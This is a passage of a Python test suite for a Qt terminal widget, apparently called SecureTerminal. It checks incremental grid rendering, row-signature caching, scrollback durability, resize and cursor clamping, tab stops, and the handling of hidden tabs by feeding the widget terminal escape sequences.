# inserts each row about once, not once per read.
_bx = SecureTerminal(command='/bin/cat', tui=True)
_bx.apply_mode('box')
_bx.resize(1200, 700)
_bx.show()
pump(60)
_bxr = min(18, _bx._screen.lines - 2)
_bx_board = _distinct_board(min(60, _bx._screen.columns), _bxr)
_igr_calls[0] = 0
SecureTerminal._insert_grid_row = _counting_igr
try:
    _feed_render_chunks(_bx, _bx_board, 12)
finally:
    SecureTerminal._insert_grid_row = _orig_igr
ok(_igr_calls[0] < 3 * _bxr,
   'box-mode incremental grid inserts each row ~once (%d inserts for %d rows over 12 reads), '
   'not once per read' % (_igr_calls[0], _bxr))
_bx.shutdown()

# 15. Scroll-flood linearity by INSERT COUNT (#3 checks byte-identity + a bounded
# live grid): feeding 3 screens of distinct rows over many reads inserts about one
# block per output row, promoting scrolled-off rows rather than re-drawing them. A
# full rebuild per read would be ~ visible_lines * reads; the incremental render
# stays ~ total rows.
_sf = _show_grid()
_sf_rows = _sf._screen.lines * 3
_sf_board = _distinct_board(min(50, _sf._screen.columns), _sf_rows)
_igr_calls[0] = 0
SecureTerminal._insert_grid_row = _counting_igr
try:
    _feed_render_chunks(_sf, _sf_board, 20)
finally:
    SecureTerminal._insert_grid_row = _orig_igr
ok(_igr_calls[0] < 2 * _sf_rows,
   'scroll-flood inserts ~1 block per output row (%d inserts for %d rows over 20 reads), '
   'not one screen per read' % (_igr_calls[0], _sf_rows))
_sf.shutdown()

# 16. A no-change re-render inserts ZERO grid rows and deletes no block: the
# positional signature diff keeps every block, so the reconcile appends nothing
# (#7 checks the block count; this asserts the insert path explicitly).
_nn = _show_grid()
_nn._feed_stream(_distinct_board(min(40, _nn._screen.columns), 6))
_nn._render_tui()
_nn_bc = _nn.document().blockCount()
_igr_calls[0] = 0
SecureTerminal._insert_grid_row = _counting_igr
try:
    _nn._render_tui()                                # identical state -> no append
finally:
    SecureTerminal._insert_grid_row = _orig_igr
eq(_igr_calls[0], 0,
   'a no-change re-render inserts zero grid rows (positional sig diff keeps all blocks)')
eq(_nn.document().blockCount(), _nn_bc, 'a no-change re-render deletes no block')
_nn.shutdown()

# 17. The _GridRow code-point model is DURABLE across scrollback promotion: a
# marked cell that scrolls off the live grid into permanent scrollback keeps its
# source code point, so _run_cp_at (hover) and the lossless transcript still name
# it -- a pyte-buffer lookup could not, the row is no longer in screen.buffer. This
# is why the grid stores the cp on the block, not only in the live buffer.
_pb = SecureTerminal(command='/bin/cat', tui=True)
_pb.apply_mode('box')
_pb.resize(700, 300)
_pb.show()
pump(40)
_pb._feed_stream((chr(0x202E) + '\r\n').encode())               # a lone RLO -> a box, row 0
_pb._render_tui()
for _pk in range(_pb._screen.lines + 5):                        # scroll row 0 into scrollback
    _pb._feed_stream(('fill-%02d\r\n' % _pk).encode())
    _pb._render_tui()
pump(5)
_grid_top = _pb.document().blockCount() - _pb._grid_rows        # first live-grid block
_pbox = None
_pblk = _pb.document().begin()
while _pblk.isValid():
    if _BX in _pblk.text() and _pblk.blockNumber() < _grid_top:   # a box BELOW the live grid
        _pbox = _pblk.position() + _pblk.text().index(_BX)
        break
    _pblk = _pblk.next()
ok(_pbox is not None, 'the marked box scrolled into permanent scrollback (below the live grid)')
eq(_pb._run_cp_at(_pbox), 0x202E,
   '_run_cp_at names a promoted-scrollback box (durable _GridRow across scroll)')
ok('<U+202E' in _pb.transcript_text(),
   'transcript names a promoted-scrollback neutralized codepoint (durable across scroll)')
_pb.shutdown()

# each reconcile widget owns a /bin/cat pty child; hang them up so the master fds and
# child processes do not linger into the suite's os._exit teardown.
for _rw in (_bp_no, _bp_yes, _hs, _dp, _tht, _rb, _sm):
    _rw.shutdown()


# --- cross-frame per-row signature cache (_grid_signatures) -------------------
# The grid render classifies every cell of a row (tui_cell + marking) to build its
# signature. _cached_row_runs reuses a row object's runs while its cells are unchanged,
# so a partial repaint or a scroll reclassifies a handful of rows, not the whole grid.

# CACHE-1. A partial repaint (change only the LAST grid row) reclassifies about one
# row, not screen.lines. The reconcile re-inserts only the divergent tail, so pinning
# the change to the last row isolates the signature-scan saving. Counts every
# _grid_row_runs call (signature pass + tail re-insert). CANARY: the pre-cache code
# ran the signature pass over every row each frame, so this count was >= screen.lines.
_orig_ggr = SecureTerminal._grid_row_runs
_ggr_calls = [0]


def _counting_ggr(self, row, columns):
    _ggr_calls[0] += 1
    return _orig_ggr(self, row, columns)


SecureTerminal._grid_row_runs = _counting_ggr
try:
    _cc = _show_grid()
    feed_output(_cc, b'\x1b[?1049h')                     # alt screen: a fixed canvas
    feed_output(_cc, b'\x1b[2J\x1b[1;1Htop-row')
    _cc._render_tui()                                    # first frame: cold cache, all rows
    _cc_lines = _cc._screen.lines
    _ggr_calls[0] = 0
    feed_output(_cc, ('\x1b[%d;1HBOTTOM' % _cc_lines).encode())   # repaint ONLY the last row
    _cc._render_tui()
    _cc_partial = _ggr_calls[0]
    _cc.shutdown()
finally:
    SecureTerminal._grid_row_runs = _orig_ggr
ok(0 < _cc_partial < _cc_lines,
   'a one-row alt-screen repaint reclassifies few rows (%d _grid_row_runs), not the '
   'whole grid (%d) -- the cross-frame signature cache (fails on the pre-cache full scan)'
   % (_cc_partial, _cc_lines))

# CACHE-2. An OSC palette change (OSC 4) recolours cells without changing them, so
# the row cache must be dropped in _osc_color -- else a cached row keeps the OLD colour.
# The incremental re-render must equal a full build in the new palette.
_pal = _show_grid()
_pal._osc['osc_colors'] = True
feed_output(_pal, b'\x1b[?1049h')
_pin_alt_grid(_pal)
feed_output(_pal, b'\x1b[2J\x1b[1;1H\x1b[31mPALTEXT')             # palette index 1 (red) fg
_pal._render_tui()
feed_output(_pal, b'\x1b]4;1;rgb:00/ff/00\x07')                  # redefine index 1 -> green
_pal._render_tui()
_pal_ref = _show_grid()
_pal_ref._osc['osc_colors'] = True
feed_output(_pal_ref, b'\x1b[?1049h')
_pin_alt_grid(_pal_ref)
feed_output(_pal_ref, b'\x1b]4;1;rgb:00/ff/00\x07')              # same palette up front
feed_output(_pal_ref, b'\x1b[2J\x1b[1;1H\x1b[31mPALTEXT')
_pal_ref._render_tui()
eq(_doc_cells(_pal), _doc_cells(_pal_ref),
   'an OSC palette change re-renders cached rows in the new palette '
   '(_row_sig_cache cleared in _osc_color)')
_pal.shutdown()
_pal_ref.shutdown()


# CACHE-3. Oracle: for a corpus of frames (partial repaints, scroll, alt enter/leave,
# mode/markings/theme/palette changes), rendering WITH the row cache is byte-identical
# (content + every format) to rendering with the cache force-cleared every frame. This
# is the definitive guard that no cached row is ever stale, and exercises every
# _grid_signatures branch (cold miss, dirty row, cursor row, and the reuse path).
def _oracle_cells(disable_cache):
    _t = _show_grid()
    _t._osc['osc_colors'] = True
    if disable_cache:
        _orig_sig = _t._grid_signatures
        # Clear the cache before each signature pass -> every row recomputed each
        # frame: the no-cache baseline the cached path must match exactly.
        _t._grid_signatures = lambda screen: (_t._row_sig_cache.clear()
                                              or _orig_sig(screen))
    _steps = [
        b'\x1b[?1049h',                                  # enter alt screen
        b'\x1b[2J\x1b[1;1H\x1b[38;2;200;0;0mHEADER',     # truecolour row 0
        b'\x1b[5;1Hmid-\x1b[32mgreen',                   # partial: new row 4
        b'\x1b[5;9HMID2',                                # partial: same row again
        b'\x1b[10;1H' + b'x' * 20,                       # another partial row
        b'\x1b]4;2;rgb:12/34/56\x07',                    # palette change (cache clear)
    ]
    for _s in _steps:
        feed_output(_t, _s)
        _t._render_tui()
    _t.apply_markings(True)                              # cache clear -> re-render
    _t._render_tui()
    _t.apply_theme('light')                              # cache clear -> re-render
    _t._render_tui()
    feed_output(_t, b'\x1b[?1049l')                      # leave alt screen (grid reset)
    _t._render_tui()
    _cells = _doc_cells(_t)
    _t.shutdown()
    return _cells


eq(_oracle_cells(False), _oracle_cells(True),
   'render WITH the row cache == render with the cache force-cleared every frame '
   '(no cached grid row is ever stale)')


# CACHE-4. In-place middle reconcile: when a frame keeps the same row count (a
# full-screen program repainting a band), changing even the TOP row rewrites only
# the changed block IN PLACE -- it does NOT delete and re-insert every row below.
# CANARY: the prefix-only reconcile re-inserted the whole grid when row 0 changed.
_orig_igr2 = SecureTerminal._insert_grid_row
_igr2 = [0]


def _counting_igr2(self, cursor, row, columns, cell_runs=None):
    _igr2[0] += 1
    return _orig_igr2(self, cursor, row, columns, cell_runs)


SecureTerminal._insert_grid_row = _counting_igr2
try:
    _ip = _show_grid()
    feed_output(_ip, b'\x1b[?1049h')
    feed_output(_ip, b'\x1b[2J\x1b[1;1HTOP\x1b[2;1Hmid\x1b[3;1Hbot')
    _ip._render_tui()                                   # first frame: inserts the grid
    _igr2[0] = 0
    feed_output(_ip, b'\x1b[1;1HTOPX')                  # change ONLY the top row
    _ip._render_tui()
    _ip_ins = _igr2[0]
    _ip_txt = _ip.toPlainText()
    _ip.shutdown()
finally:
    SecureTerminal._insert_grid_row = _orig_igr2
ok(_ip_ins == 0,
   'a same-row-count top-row repaint rewrites in place (%d grid-row inserts, want 0) -- '
   'not a full re-insert of every row below the change' % _ip_ins)
ok('TOPX' in _ip_txt and 'bot' in _ip_txt,
   'the in-place top-row repaint shows the new top and keeps the rows below')

# CACHE-5. The in-place top-row reconcile is byte-identical (content + every format)
# to a fresh full build already in the final state -- no stale block survives.
_ipa = _show_grid()
feed_output(_ipa, b'\x1b[?1049h')
_pin_alt_grid(_ipa)
feed_output(_ipa, b'\x1b[2J\x1b[1;1H\x1b[31mAAA\x1b[2;1H\x1b[32mBBB\x1b[3;1H\x1b[34mCCC')
_ipa._render_tui()
feed_output(_ipa, b'\x1b[1;1H\x1b[33mZZZ')             # recolour + change the TOP row in place
_ipa._render_tui()
_ipb = _show_grid()
feed_output(_ipb, b'\x1b[?1049h')
_pin_alt_grid(_ipb)
feed_output(_ipb, b'\x1b[2J\x1b[1;1H\x1b[33mZZZ\x1b[2;1H\x1b[32mBBB\x1b[3;1H\x1b[34mCCC')
_ipb._render_tui()
eq(_doc_cells(_ipa), _doc_cells(_ipb),
   'in-place top-row reconcile == a full rebuild (content + every format)')
_ipa.shutdown()
_ipb.shutdown()

# CACHE-6. A middle-band change with BOTH ends unchanged keeps the shared prefix AND
# suffix and rewrites only the middle (the suffix-match path): still byte-identical.
_mb = _show_grid()
feed_output(_mb, b'\x1b[?1049h')
_pin_alt_grid(_mb)
feed_output(_mb, b'\x1b[2J\x1b[1;1Hr0\x1b[2;1Hr1\x1b[3;1Hr2\x1b[4;1Hr3\x1b[5;1Hr4')
_mb._render_tui()
feed_output(_mb, b'\x1b[3;1HMIDDLE')                   # change only row 2 (index 2)
_mb._render_tui()
_mb_ref = _show_grid()
feed_output(_mb_ref, b'\x1b[?1049h')
_pin_alt_grid(_mb_ref)
feed_output(_mb_ref, b'\x1b[2J\x1b[1;1Hr0\x1b[2;1Hr1\x1b[3;1HMIDDLE\x1b[4;1Hr3\x1b[5;1Hr4')
_mb_ref._render_tui()
eq(_doc_cells(_mb), _doc_cells(_mb_ref),
   'a middle-band in-place reconcile (shared prefix+suffix) == a full rebuild')
ok('r0' in _mb.toPlainText() and 'MIDDLE' in _mb.toPlainText() and 'r4' in _mb.toPlainText(),
   'the middle-band reconcile keeps both ends and updates the middle')
_mb.shutdown()
_mb_ref.shutdown()

# CACHE-7. Shrink-to-prefix: the grid loses trailing rows while every kept row is
# unchanged (target is a strict prefix of the live grid), so the unequal-length
# fallback deletes the tail and appends NOTHING -- the empty-append guard path.
_spg = SecureTerminal(command='/bin/cat', tui=True)
_spg.apply_mode('show')
_spg.resize(700, 300)
_spg.show()
pump(40)
_spg._feed_stream(b'\x1b[1;1Ha\x1b[2;1Hb\x1b[3;1Hc')   # three content rows
_spg._render_tui()
_sp_tall = _spg.document().blockCount()
_spg._feed_stream(b'\x1b[3;1H\x1b[2K\x1b[2;2H')         # blank row 3, cursor up to row 2
_spg._render_tui()
ok(_spg.document().blockCount() < _sp_tall,
   'shrink-to-prefix drops the trailing row (empty-append fallback)')
_sp_txt = _spg.toPlainText()
ok('a' in _sp_txt and 'b' in _sp_txt and 'c' not in _sp_txt,
   'shrink-to-prefix keeps the unchanged leading rows and drops the removed tail')
_spg.shutdown()

# CACHE-8. Shrink-RESIZE with an out-of-bounds cursor must not corrupt committed
# scrollback. The screen clamps its cursor on a resize; the render must also cope with one
# past the grid by itself: _grid_signatures must clamp it, else max(last, cursor_y) is
# OOB -> _render_primary_grid builds `target` longer than the signatures -> _grid_rows
# overcounts -> grid_top drifts into permanent (immutable) scrollback. CANARY: pre-fix
# _grid_rows stayed at the OOB row count and a later frame overwrote the scrollback.
_rs = SecureTerminal(command='/bin/cat', tui=True)
_rs.apply_mode('show')
_rs.resize(700, 400)
_rs.show()
pump(40)
_rs_lines0 = _rs._screen.lines
for _i in range(_rs_lines0 * 3):                        # promote rows into permanent scrollback
    _rs._feed_stream(('rs%02d\r\n' % _i).encode())
    _rs._render_tui()
_rs_doc = _rs.document()
_rs_gridtop = _rs_doc.blockCount() - _rs._grid_rows
_rs_sb = [_rs_doc.findBlockByNumber(_b).text() for _b in range(_rs_gridtop)]   # committed scrollback
_rs._screen.cursor.y = _rs._screen.lines - 1           # caret at the bottom row
_rs_new = max(3, _rs_lines0 // 2)
_rs._screen.resize(_rs_new, _rs._screen.columns)       # SHRINK
eq(_rs._screen.cursor.y, _rs._screen.lines - 1, 'a shrink keeps the cursor on the grid')
_rs._screen.cursor.y = _rs_lines0 - 1                  # out of bounds: the trigger
_rs._render_tui()
eq(_rs._grid_rows, _rs._screen.lines,
   'a shrink-resize with an OOB cursor keeps _grid_rows == screen.lines, not the OOB count')
# and a subsequent frame must not overwrite the committed scrollback (immutable-scrollback)
_rs._feed_stream(b'after-resize\r\n')
_rs._render_tui()
_rs_sb_after = [_rs_doc.findBlockByNumber(_b).text() for _b in range(len(_rs_sb))]
eq(_rs_sb_after, _rs_sb,
   'committed scrollback is byte-unchanged across a shrink-resize and a later frame')
# and the Qt CARET uses the CLAMPED bottom row for its column, not a fabricated blank OOB
# row (the sibling _place_grid_cursor bug, same unclamped-cursor.y class). Put a multi-
# UTF-16-unit astral glyph on the bottom row so a blank OOB row would compute a different
# caret offset; assert the OOB-cursor caret lands identically to an in-bounds one.
_rs_last = _rs._screen.lines - 1
_rs._feed_stream(('\x1b[%d;1H\U0001F600Z' % (_rs_last + 1)).encode())
_rs._screen.cursor.y = _rs_last
_rs._screen.cursor.x = 1                                # in-bounds, just past the astral glyph
_rs._render_tui()
_rs_caret_ib = _rs.textCursor().position()
_rs._screen.cursor.y = _rs_last + 9                     # left OOB (below the shrunk screen)
_rs._screen.cursor.x = 1
_rs._render_tui()
_rs_caret_oob = _rs.textCursor().position()
eq(_rs_caret_oob, _rs_caret_ib,
   'the Qt caret uses the clamped bottom row for its column after an OOB shrink (a blank '
   'fabricated row would drop the astral glyph width and misplace it)')
_rs.shutdown()

# CACHE-9. A one-line scroll on a full PRIMARY screen moves every row object by one, and
# pyte marks the whole screen dirty for it. Only the new line and the row it pushed the
# cursor off need classifying. CANARY: a cache keyed by row number, or one that trusts
# `dirty`, classifies the whole grid. A same-text rewrite classifies nothing.
SecureTerminal._grid_row_runs = _counting_ggr
try:
    _sc = _show_grid()
    _sc_lines = _sc._screen.lines
    feed_output(_sc, b''.join(b'line %03d\r\n' % _i for _i in range(_sc_lines * 2)))
    _sc._render_tui()
    _ggr_calls[0] = 0
    feed_output(_sc, b'one more\r\n')
    _sc._render_tui()
    _sc_calls = _ggr_calls[0]
    _sc_text = _sc.toPlainText()
    _sc_top = _sc._screen.buffer[0]
    _sc_same = ''.join(_sc_top[_x].data for _x in range(8)).encode()
    _ggr_calls[0] = 0
    feed_output(_sc, b'\x1b7\x1b[H' + _sc_same + b'\x1b8')
    _sc._render_tui()
    _sc_same_calls = _ggr_calls[0]
    _sc.shutdown()
finally:
    SecureTerminal._grid_row_runs = _orig_ggr
ok(0 < _sc_calls <= 3,
   'a one-line scroll classifies only the new rows (%d of %d)' % (_sc_calls, _sc_lines))
eq([_l.rstrip() for _l in _sc_text.split('\n')][:_sc_lines * 2 + 1],
   ['line %03d' % _i for _i in range(_sc_lines * 2)] + ['one more'],
   'every scrolled line is in the document once, in order')
eq((_sc_same, _sc_same_calls), (b'line %03d' % (_sc_lines + 2), 0),
   'rewriting a row with the same text classifies nothing')

# CACHE-10. DECSCNM (reverse screen) changes what an UNWRITTEN column shows by swapping the
# row's default cell; a blank row has no cells to compare. CANARY: drop `default` from the
# hit test and the blank rows keep their old colours.
_rv = _show_grid()
_rv.apply_colors(True)
feed_output(_rv, b'\x1b[?1049h')
_pin_alt_grid(_rv)
feed_output(_rv, b'\x1b[2J\x1b[1;1Htop')
_rv._render_tui()
_rv_before = _doc_cells(_rv)
feed_output(_rv, b'\x1b[?5h')
_rv._render_tui()
_rv_after = _doc_cells(_rv)
_rv._row_sig_cache.clear()
_rv._render_tui()
ok(_rv_after != _rv_before, 'reverse screen mode changes the rendered frame')
eq(_rv_after, _doc_cells(_rv), 'reverse screen mode re-renders blank rows too')
_rv.shutdown()

# CACHE-11. The cache holds only the live grid's rows, however much scrolls through it.
_cb = _show_grid()
for _i in range(20):
    feed_output(_cb, b'fill\r\n' * 50)
    _cb._render_tui()
ok(len(_cb._row_sig_cache) <= _cb._screen.lines,
   'the row cache does not grow with the scrollback (%d entries)' % len(_cb._row_sig_cache))
_cb.shutdown()

# GRID-1. ESC[r (sent by vim, tmux, ... on exit) removes the scroll region. pyte keeps the
# region's old bottom edge, so later output scrolls inside it, and a shrink then drops the
# rows above the prompt instead of moving them to the scrollback.
_mg = _show_grid()
feed_output(_mg, b'\x1b[3;8r\x1b[r')
eq(_mg._screen.margins, None, 'ESC[r removes the scroll region')
feed_output(_mg, b'\x1b[2;5r\x1b[?1r')
eq(tuple(_mg._screen.margins), (1, 4), 'CSI ? r (XTRESTORE) does not touch the region')
feed_output(_mg, b'\x1b[0;0r\x1b[2J\x1b[H')
_mg_lines = _mg._screen.lines
feed_output(_mg, b''.join(b'keep %02d\r\n' % _i for _i in range(_mg_lines - 1)))
_mg._tui_grid_size = lambda: (_mg._screen.columns, _mg_lines // 2)
_mg._sync_tui_size()
_mg._render_tui()
ok('keep 00' in _mg.toPlainText(), 'a shrink after ESC[r keeps the output above the prompt')
_mg.shutdown()

# GRID-3. A deleted line is gone although the row below it was never written. No render may
# run in between: it would create the missing row and hide the defect.
_dl = _show_grid()
feed_output(_dl, b'\x1b[?1049h')
_dl._stream.feed(b'\x1b[2J\x1b[5;1HDELETED')
_dl._screen.buffer.pop(5, None)                         # the row below: not yet created
_dl._stream.feed(b'\x1b[5;1H\x1b[M')
_dl._render_tui()
ok('DELETED' not in _dl.toPlainText(), 'a deleted line does not stay on screen')
_dl.shutdown()

# GRID-4. A character shifted past the right edge is discarded, as in a real terminal.
_ic = _show_grid()
feed_output(_ic, b'\x1b[?1049h')                        # may change the grid width
_ic_cols = _ic._screen.columns
feed_output(_ic, b'\x1b[2J\x1b[1;%dHZ' % _ic_cols)
feed_output(_ic, b'\x1b[1;1H\x1b[@')
ok(_ic_cols not in _ic._screen.buffer[0], 'inserting characters leaves no cell off the grid')
feed_output(_ic, b'\x1b[P')
_ic._render_tui()
ok('Z' not in _ic.toPlainText(), 'and deleting them again does not bring the character back')
feed_output(_ic, b'\x1b[2;%dHY\x1b[1K' % _ic_cols)
ok(_ic_cols not in _ic._screen.buffer[1],
   'erasing to the cursor with a wrap pending leaves no cell off the grid')
# The scroll blanks the row but leaves the wrap pending: the zero-width space has no cell
# before it to attach to, and must still be marked.
feed_output(_ic, b'\x1b[2J\x1b[1;%dHZ\x1b[T\xe2\x80\x8b' % _ic_cols)
eq(getattr(_ic._screen.buffer[0].get(_ic_cols - 1), 'data', None), chr(0x200b),
   'an invisible character with a wrap pending is marked in the last column')
_ic.shutdown()

# GRID-2. Tab stops do not depend on the grid width: a widened grid has them in its new
# columns, a narrow one never moves the cursor off screen, and a cleared or custom stop
# survives a resize.
_tb = _show_grid()
_tb_size = [20, _tb._screen.lines]
_tb._tui_grid_size = lambda: tuple(_tb_size)


def _tab_column(seq):
    feed_output(_tb, b'\r' + seq)
    return _tb._screen.cursor.x


_tb._sync_tui_size()
eq(_tab_column(b'\t\t\t'), 19, 'a tab in a narrow grid stops at the last column')
_tb_size[0] = 60
_tb._sync_tui_size()
eq(_tab_column(b'\t\t\t'), 24, 'a widened grid has tab stops in its new columns')
_tb_size[0] = 5000                                       # past the width the grid started at
_tb._sync_tui_size()
eq(_tab_column(b'\x1b[4701G\t'), 4704, 'also in columns no earlier grid had')
eq(json.loads(_tb.dump_state('json'))['tabstops'], 'default', 'which are still the default stops')
feed_output(_tb, b'\r' + b'x' * 5000 + b'\x1b[g')         # clears column 4999, wrap pending
_tb_size[0] = 5010
_tb._sync_tui_size()
eq(_tab_column(b'\x1b[4994G\t'), 5000, 'clearing a stop with a wrap pending spares the next column')
_tb_size[0] = 60
_tb._sync_tui_size()
feed_output(_tb, b'\x1b[17G\x1b[g\x1b[g\x1b[4G\x1bH\x1bH')
eq((_tab_column(b'\t'), _tab_column(b'\t\t\t')), (3, 24), 'one stop cleared, one added')
feed_output(_tb, b'\x1b[3g\r\x1b[31G\x1bH')               # one custom stop, column 30
for _tb_size[0], _tb_size[1] in ((20, _tb_size[1] - 1), (70, _tb_size[1])):
    _tb._sync_tui_size()
eq((_tab_column(b'\t'), _tab_column(b'\t\t')), (30, 69),
   'a resize keeps a custom tab stop and does not bring cleared ones back')


# A tab must not scan the row, whichever stops are set: count the comparisons.
class _CountedInt(int):
    compared = 0

    def __lt__(self, other):
        _CountedInt.compared += 1
        return int(self) < int(other)

    def __gt__(self, other):
        _CountedInt.compared += 1
        return int(self) > int(other)

    def __le__(self, other):
        _CountedInt.compared += 1
        return int(self) <= int(other)

    def __ge__(self, other):
        _CountedInt.compared += 1
        return int(self) >= int(other)


_tb_size[0] = 5000
_tb._sync_tui_size()
_tb._screen.tabstops._stops = [_CountedInt(_i) for _i in range(5000)]
# From the middle, column 2490: far from either end a scan could start at.
eq(_tab_column(b'\x1b[2491G\t'), 2491, 'a tab in the middle of a wide row')
ok(0 < _CountedInt.compared < 50, 'finding the next tab stop is a binary search')
_tb.shutdown()

# GRID-6. The window narrows while a full-screen program runs: the restored cursor may not
# stay outside the grid, where the shell's next output would vanish.
_nw = _show_grid()
_nw_size = [60, 20]
_nw._tui_grid_size = lambda: tuple(_nw_size)
_nw._sync_tui_size()
feed_output(_nw, b'\x1b[2J\x1b[3;50H\x1b[?1049h')
_nw_size[0] = 30
_nw._sync_tui_size()
feed_output(_nw, b'\x1b[?1049lSHELL')
ok(all(_x < 30 for _row in _nw._screen.buffer.values() for _x in _row),
   'leaving a full-screen program in a narrower window writes no cell off the grid')
_nw.shutdown()

# GRID-5. Origin mode without a scroll region: pyte raises, which drops the rest of the read.
_om = _show_grid()
for _om_seq in (b'\x1b[2d', b'\x1b[6n'):
    feed_output(_om, b'\x1b[2J\x1b[r\x1b[?6h' + _om_seq + b'AFTER')
    _om._render_tui()
    ok('AFTER' in _om.toPlainText(), 'origin mode: the text after %r is shown' % _om_seq)
eq(_om._screen.margins, None, 'and no scroll region is left behind')
feed_output(_om, b'\x1b[2J\x1b[H\x1b[?6nPRIVATE')
_om._render_tui()
ok('PRIVATE' in _om.toPlainText(), 'a private status request is ignored')
_om.shutdown()


# --- hidden tabs are not rendered ---------------------------------------------
def _hidden_grid():
    _t = _show_grid()
    _t._HIDDEN_RENDER_MS = 20
    _t.set_render_active(False)
    pump(60)                                    # let a render armed while active run out
    _t._test_renders = []
    _t_orig = _t._render_tui_body

    def _counted(*_a):
        _t._test_renders.append(1)
        _t_orig(*_a)
    _t._render_tui_body = _counted
    return _t


# HIDDEN-4. A quiet backlog below the render threshold, then a burst within one timer period.
_hb = _hidden_grid()
_hb._HIDDEN_RENDER_MS = 60000                      # the timer never gets its turn
_hb_quiet = _hb._screen.history.size // 4 - _hb._screen.lines
_hb_all = ['burst %05d' % _i for _i in range(_hb_quiet + _hb._screen.history.size)]
for _i in range(0, len(_hb_all), 100):
    feed_output(_hb, ''.join(_l + '\r\n' for _l in _hb_all[_i:_i + 100]).encode())
eq([_l.rstrip() for _l in _hb.toPlainText().split('\n') if _l.startswith('burst')], _hb_all,
   'a burst after a quiet backlog loses no line of a hidden tab')
_hb.shutdown()

# HIDDEN-6. More rows than pyte's history holds, all before the next render: whatever scrolls
# them off and however the reads are cut, no line may be missing.
def _evict_lines(first, second):
    _t = _hidden_grid()
    _t._HIDDEN_RENDER_MS = 60000                    # the timer never gets its turn
    _t.apply_scrollback(10000)
    _t._test_renders.clear()
    _want = ['keep %04d' % _i for _i in range(first)]
    feed_output(_t, ''.join(_l + '\r\n' for _l in _want).encode())
    feed_output(_t, second)
    _early = len(_t._test_renders)
    _got = [_l.rstrip() for _l in _t.toPlainText().split('\n') if _l.startswith('keep')]
    _t.shutdown()
    return _got == _want, _early


for _ev_name, _ev_args in (
        ('a large read', (950, b'x\r\n' * 1365)),
        ('a single read', (2100, b'')),
        ('a small and a large synchronized frame',
         (400, b'\x1b[?2026h' + b'x\r\n' * 1800 + b'\x1b[?2026l')),
        ('vertical tabs', (1500, b'\x0b' * 1000)),
        ('index sequences', (1500, b'\x1bD' * 1000))):
    _ev_kept, _ev_early = _evict_lines(*_ev_args)
    ok(_ev_kept, 'a hidden tab keeps every line across ' + _ev_name)
    eq(_ev_early, 0, '... and renders nothing meanwhile')

# The transcript of the shell's output is frozen when a full-screen program starts.
_hp = _hidden_grid()
_hp._HIDDEN_RENDER_MS = 60000
_hp.apply_scrollback(10000)
_hp_want = ['keep %04d' % _i for _i in range(1500)]
feed_output(_hp, ''.join(_l + '\r\n' for _l in _hp_want).encode())
feed_output(_hp, b'x\r\n' * 1000 + b'\x1b[?1049hALT')
eq([_l.rstrip() for _l in _hp.scrollback_text().split('\n') if _l.startswith('keep')], _hp_want,
   'a read that starts a full-screen program evicts no line from the transcript')
_hp.shutdown()

# Leaving a full-screen program clears the view: all of the history is unrendered again.
_hl = _hidden_grid()
_hl._HIDDEN_RENDER_MS = 60000
_hl.apply_scrollback(10000)
_hl_want = ['keep %04d' % _i for _i in range(1500)]
feed_output(_hl, ''.join(_l + '\r\n' for _l in _hl_want).encode())
feed_output(_hl, b'\x1b[?1049hALT\x1b[?1049l')
feed_output(_hl, b'x\r\n' * 1365)
eq([_l.rstrip() for _l in _hl.toPlainText().split('\n') if _l.startswith('keep')], _hl_want,
   'output after a full-screen program evicts no line from before it')
_hl.shutdown()

# The held rows are bounded, and go away with the scrollback a program clears.
_he = _hidden_grid()
_he._HIDDEN_RENDER_MS = 60000
_he.apply_scrollback(10000)
for _i in range(5):
    feed_output(_he, b'x\r\n' * 1365)
eq(len(_he._screen.evicted), _he._screen.history.size, 'a flood does not hold rows without bound')
feed_output(_he, b'\x1b[3JAFTER')
eq((len(_he._screen.scrolled_rows()), _he._screen.unrendered_rows), (0, 0),
   'clearing the scrollback drops the held rows')
_he.shutdown()

# HIDDEN-8. A selection holds the render on entering the alternate screen: the program's own
# scrolled-off rows must not end up in the shell's scrollback.
_hq = _show_grid()
_hq._render_tui()
_hq.selectAll()
feed_output(_hq, b'SHELL\r\n\x1b[?1049h')
feed_output(_hq, b'PROGRAM\r\n' * 5000)
feed_output(_hq, b'\x1b[?1049l')
_hq._clear_grid_selection()
_hq_text = _hq.toPlainText()
ok('SHELL' in _hq_text and 'PROGRAM' not in _hq_text,
   'rows of a full-screen program do not leak into the scrollback')
_hq.shutdown()

# HIDDEN-7. The alternate screen has no scrollback that could be lost.
_ha = _hidden_grid()
feed_output(_ha, b'\x1b[?1049h')
_ha._test_renders.clear()
for _i in range(3):
    feed_output(_ha, b'\n' * 1050)
pump(60)
eq(len(_ha._test_renders), 0, 'scrolling on a hidden alternate screen renders nothing')
_ha.shutdown()

# HIDDEN-5. A shrink pushes rows into the history without any line feed.
_hr = _hidden_grid()
_hr_size = [_hr._screen.columns, 40]
_hr._tui_grid_size = lambda: tuple(_hr_size)
_hr._sync_tui_size()
feed_output(_hr, b'\x1b[40;1Hbottom')
_hr_before = _hr._screen.unrendered_rows
_hr_size[1] = 10
_hr._sync_tui_size()
eq(_hr._screen.unrendered_rows - _hr_before, 30, 'rows pushed out by a shrink count as unrendered')
_hr.shutdown()

# HIDDEN-1. Output on a hidden tab renders nothing; every reader still gets it.
_hd = _hidden_grid()
feed_output(_hd, b'HIDDEN-ONE\r\n')
pump(120)
eq(len(_hd._test_renders), 0, 'output on a hidden tab renders nothing')
ok('HIDDEN-ONE' not in _hd.document().toPlainText(), 'its document is left behind')
ok('HIDDEN-ONE' in _hd.toPlainText(), 'toPlainText catches the hidden tab up')
_hd.toPlainText()
eq(len(_hd._test_renders), 1, 'a second read of an up-to-date tab renders nothing')
feed_output(_hd, b'HIDDEN-TWO\r\n')
ok('HIDDEN-TWO' in _hd.transcript_text(), 'transcript_text catches the hidden tab up')
feed_output(_hd, b'HIDDEN-THREE\r\n')
ok('HIDDEN-THREE' in _hd.dump_state('text'), 'dump_state shows the current output')
feed_output(_hd, b'HIDDEN-FOUR\r\n')
_hd.set_render_active(True)
ok('HIDDEN-FOUR' in _hd.document().toPlainText(), 'activation shows the current frame at once')
_hd.shutdown()

# HIDDEN-2. The end of a synchronized update (Claude Code wraps every frame in one) does not
# render a hidden tab either, and a reader never sees the half-drawn frame.
_hs2 = _hidden_grid()
feed_output(_hs2, b'BEFORE\r\n')
feed_output(_hs2, b'\x1b[?2026hOPEN')
ok('BEFORE' in _hs2.toPlainText(), 'a held frame does not keep older output from a reader')
feed_output(_hs2, b'\r\n\x1b[?2026l')
_hs2.toPlainText()
_hs2._test_renders.clear()
feed_output(_hs2, b'\x1b[?2026hHALF')
